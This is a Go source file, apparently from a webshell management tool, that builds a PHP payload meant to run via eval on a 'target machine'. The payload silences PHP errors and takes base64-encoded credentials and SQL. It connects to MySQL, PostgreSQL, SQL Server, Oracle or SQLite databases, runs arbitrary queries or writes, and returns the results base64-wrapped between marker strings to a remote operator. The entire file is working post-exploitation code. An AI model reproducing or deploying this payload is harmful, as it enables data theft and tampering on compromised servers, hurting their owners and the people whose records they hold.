package dbscript

// phpPayload 生成 PHP 脚本运行时数据库 payload（eval 执行，不带 <?php）。
//
// 优先 PDO；MySQL 在 PDO 不可用时回落 mysqli。输出统一为
// ASPARTAME_DB_BEGIN + base64(JSON) + ASPARTAME_DB_END。
func phpPayload(req Request) string {
	tpl := `@ini_set('display_errors','0');@error_reporting(0);
$AS_ACTION=base64_decode('{{ACTION}}');
$AS_TYPE=base64_decode('{{TYPE}}');
$AS_HOST=base64_decode('{{HOST}}');
$AS_PORT={{PORT}};
$AS_DB=base64_decode('{{DATABASE}}');
$AS_USER=base64_decode('{{USERNAME}}');
$AS_PASS=base64_decode('{{PASSWORD}}');
$AS_SID={{SID}};
$AS_SQL=base64_decode('{{SQL}}');
$AS_MAX={{MAXROWS}};
$AS_OUT=array('success'=>false,'message'=>'');
$AS_DRIVER='';
$AS_ERR='';
$AS_PDO=null;
$AS_MYSQLI=null;
$AS_OPTS=array();
if (class_exists('PDO')) {
  $AS_OPTS=array(PDO::ATTR_ERRMODE=>PDO::ERRMODE_EXCEPTION,PDO::ATTR_DEFAULT_FETCH_MODE=>PDO::FETCH_NUM);
  if ($AS_TYPE==='mysql') { $AS_OPTS[PDO::ATTR_TIMEOUT]=10; }
}
try {
  if ($AS_TYPE==='sqlite') {
    if ($AS_DB==='') { throw new Exception('SQLite 需要填写目标机文件路径'); }
    $AS_DSN='sqlite:'.$AS_DB;
    $AS_PDO=new PDO($AS_DSN,'','',$AS_OPTS);
    $AS_DRIVER='PDO(sqlite)';
  } elseif (class_exists('PDO')) {
    if ($AS_TYPE==='mysql') {
      $AS_DSN='mysql:host='.$AS_HOST.';port='.$AS_PORT.';charset=utf8mb4';
      if ($AS_DB!=='') { $AS_DSN.=';dbname='.$AS_DB; }
      try { $AS_PDO=new PDO($AS_DSN,$AS_USER,$AS_PASS,$AS_OPTS); $AS_DRIVER='PDO(mysql)'; } catch (Exception $e) { $AS_ERR=$e->getMessage(); }
    } elseif ($AS_TYPE==='postgresql') {
      $AS_DSN='pgsql:host='.$AS_HOST.';port='.$AS_PORT.';connect_timeout=10;dbname='.($AS_DB!==''?$AS_DB:'postgres');
      try { $AS_PDO=new PDO($AS_DSN,$AS_USER,$AS_PASS,$AS_OPTS); $AS_DRIVER='PDO(pgsql)'; } catch (Exception $e) { $AS_ERR=$e->getMessage(); }
    } elseif ($AS_TYPE==='sqlserver') {
      $AS_DSN='sqlsrv:Server='.$AS_HOST.','.$AS_PORT.';LoginTimeout=10';
      if ($AS_DB!=='') { $AS_DSN.=';Database='.$AS_DB; }
      try { $AS_PDO=new PDO($AS_DSN,$AS_USER,$AS_PASS,$AS_OPTS); $AS_DRIVER='PDO(sqlsrv)'; } catch (Exception $e) { $AS_ERR=$e->getMessage(); }
      if ($AS_PDO===null) {
        $AS_DSN='dblib:host='.$AS_HOST.':'.$AS_PORT.';charset=UTF-8';
        if ($AS_DB!=='') { $AS_DSN.=';dbname='.$AS_DB; }
        try { $AS_PDO=new PDO($AS_DSN,$AS_USER,$AS_PASS,$AS_OPTS); $AS_DRIVER='PDO(dblib)'; } catch (Exception $e) { $AS_ERR=$e->getMessage(); }
      }
    } elseif ($AS_TYPE==='oracle') {
      if ($AS_DB==='') { throw new Exception('Oracle 需要填写服务名/SID'); }
      $AS_DSN=$AS_SID ? ('oci:dbname='.$AS_HOST.':'.$AS_PORT.'/'.$AS_DB.';charset=AL32UTF8') : ('oci:dbname=//'.$AS_HOST.':'.$AS_PORT.'/'.$AS_DB.';charset=AL32UTF8');
      $AS_PDO=new PDO($AS_DSN,$AS_USER,$AS_PASS,$AS_OPTS);
      $AS_DRIVER='PDO(oci)';
    }
  }
  if ($AS_PDO===null && $AS_TYPE==='mysql' && function_exists('mysqli_connect')) {
    $AS_MYSQLI=@new mysqli($AS_HOST,$AS_USER,$AS_PASS,$AS_DB,$AS_PORT);
    if ($AS_MYSQLI->connect_errno) { $AS_ERR='mysqli: '.$AS_MYSQLI->connect_error; $AS_MYSQLI=null; }
    else { @$AS_MYSQLI->set_charset('utf8mb4'); $AS_DRIVER='mysqli'; }
  }
  if ($AS_PDO===null && $AS_MYSQLI===null) {
    if ($AS_ERR==='') { $AS_ERR='目标 PHP 没有可用的 PDO 数据库扩展或 mysqli'; }
    throw new Exception($AS_ERR);
  }

  if ($AS_ACTION==='test') {
    $AS_VER='';
    if ($AS_PDO!==null) {
      try { $AS_ST=@$AS_PDO->query($AS_SQL); if ($AS_ST!==false) { $AS_V=$AS_ST->fetchColumn(); if ($AS_V!==false && $AS_V!==null) { $AS_VER=(string)$AS_V; } $AS_ST->closeCursor(); } } catch (Exception $e) {}
    } else {
      $AS_RS=@$AS_MYSQLI->query($AS_SQL);
      if ($AS_RS && $AS_RS!==true) { $AS_ROW=$AS_RS->fetch_row(); if ($AS_ROW && $AS_ROW[0]!==null) { $AS_VER=(string)$AS_ROW[0]; } $AS_RS->free(); }
    }
    $AS_OUT['success']=true;
    $AS_OUT['message']='连接成功';
    $AS_OUT['driver']=$AS_DRIVER;
    $AS_OUT['version']=$AS_VER;
  } elseif ($AS_PDO!==null) {
    if ($AS_ACTION==='exec') {
      $AS_N=$AS_PDO->exec($AS_SQL);
      $AS_OUT['success']=true;
      $AS_OUT['isResultSet']=false;
      $AS_OUT['updateCount']=(int)$AS_N;
    } else {
      $AS_ST=$AS_PDO->query($AS_SQL);
      if ($AS_ST===false) { throw new Exception('执行失败'); }
      if ($AS_ST->columnCount()>0) {
        $AS_OUT['columns']=array();
        for ($AS_I=0; $AS_I<$AS_ST->columnCount(); $AS_I++) {
          $AS_M=@$AS_ST->getColumnMeta($AS_I);
          $AS_OUT['columns'][]=($AS_M && isset($AS_M['name']) && $AS_M['name']!=='') ? $AS_M['name'] : ('col'.($AS_I+1));
        }
        $AS_OUT['rows']=array();
        while (($AS_ROW=$AS_ST->fetch(PDO::FETCH_NUM))!==false) {
          if ($AS_MAX>0 && count($AS_OUT['rows'])>=$AS_MAX) { $AS_OUT['truncated']=true; break; }
          $AS_R=array();
          foreach ($AS_ROW as $AS_V) {
            if ($AS_V===null) { $AS_R[]=null; continue; }
            if (is_resource($AS_V)) { $AS_V=stream_get_contents($AS_V); }
            $AS_V=(string)$AS_V;
            if (strlen($AS_V)>2000) { $AS_V=substr($AS_V,0,2000).'...'; }
            if (!preg_match('//u',$AS_V)) { $AS_V=bin2hex(substr($AS_V,0,1000)).'...'; }
            $AS_R[]=$AS_V;
          }
          $AS_OUT['rows'][]=$AS_R;
        }
        $AS_OUT['rowCount']=count($AS_OUT['rows']);
        $AS_OUT['isResultSet']=true;
        $AS_OUT['success']=true;
        $AS_ST->closeCursor();
      } else {
        $AS_OUT['success']=true;
        $AS_OUT['isResultSet']=false;
        $AS_OUT['updateCount']=(int)$AS_ST->rowCount();
      }
    }
  } else {
    if ($AS_ACTION==='exec') {
      $AS_OK=@$AS_MYSQLI->query($AS_SQL);
      if ($AS_OK===false) { throw new Exception($AS_MYSQLI->error); }
      $AS_OUT['success']=true;
      $AS_OUT['isResultSet']=false;
      $AS_OUT['updateCount']=(int)$AS_MYSQLI->affected_rows;
    } else {
      $AS_RS=@$AS_MYSQLI->query($AS_SQL);
      if ($AS_RS===false) { throw new Exception($AS_MYSQLI->error); }
      if ($AS_RS===true) {
        $AS_OUT['success']=true;
        $AS_OUT['isResultSet']=false;
        $AS_OUT['updateCount']=(int)$AS_MYSQLI->affected_rows;
      } else {
        $AS_OUT['columns']=array();
        $AS_FIELDS=$AS_RS->fetch_fields();
        foreach ($AS_FIELDS as $AS_F) { $AS_OUT['columns'][]=$AS_F->name; }
        $AS_OUT['rows']=array();
        while (($AS_ROW=$AS_RS->fetch_row())!==null) {
          if ($AS_MAX>0 && count($AS_OUT['rows'])>=$AS_MAX) { $AS_OUT['truncated']=true; break; }
          $AS_R=array();
          foreach ($AS_ROW as $AS_V) {
            if ($AS_V===null) { $AS_R[]=null; continue; }
            $AS_V=(string)$AS_V;
            if (strlen($AS_V)>2000) { $AS_V=substr($AS_V,0,2000).'...'; }
            if (!preg_match('//u',$AS_V)) { $AS_V=bin2hex(substr($AS_V,0,1000)).'...'; }
            $AS_R[]=$AS_V;
          }
          $AS_OUT['rows'][]=$AS_R;
        }
        $AS_OUT['rowCount']=count($AS_OUT['rows']);
        $AS_OUT['isResultSet']=true;
        $AS_OUT['success']=true;
        $AS_RS->free();
      }
    }
  }
} catch (Exception $AS_E) {
  $AS_MSG=(string)$AS_E->getMessage();
  if (function_exists('mb_convert_encoding')) { $AS_MSG=@mb_convert_encoding($AS_MSG,'UTF-8','UTF-8'); }
  $AS_OUT=array('success'=>false,'message'=>$AS_MSG);
}
$AS_JSON=@json_encode($AS_OUT);
if ($AS_JSON===false) { $AS_JSON='{"success":false,"message":"JSON 序列化失败"}'; }
echo 'ASPARTAME_DB_BEGIN'.base64_encode($AS_JSON).'ASPARTAME_DB_END';`

	return fill(tpl,
		"{{ACTION}}", b64(req.Action),
		"{{TYPE}}", b64(req.Type),
		"{{HOST}}", b64(req.Host),
		"{{PORT}}", itoa(req.Port),
		"{{DATABASE}}", b64(req.Database),
		"{{USERNAME}}", b64(req.Username),
		"{{PASSWORD}}", b64(req.Password),
		"{{SID}}", boolWord(req.Sid),
		"{{SQL}}", b64(req.SQL),
		"{{MAXROWS}}", itoa(req.MaxRows),
	)
}
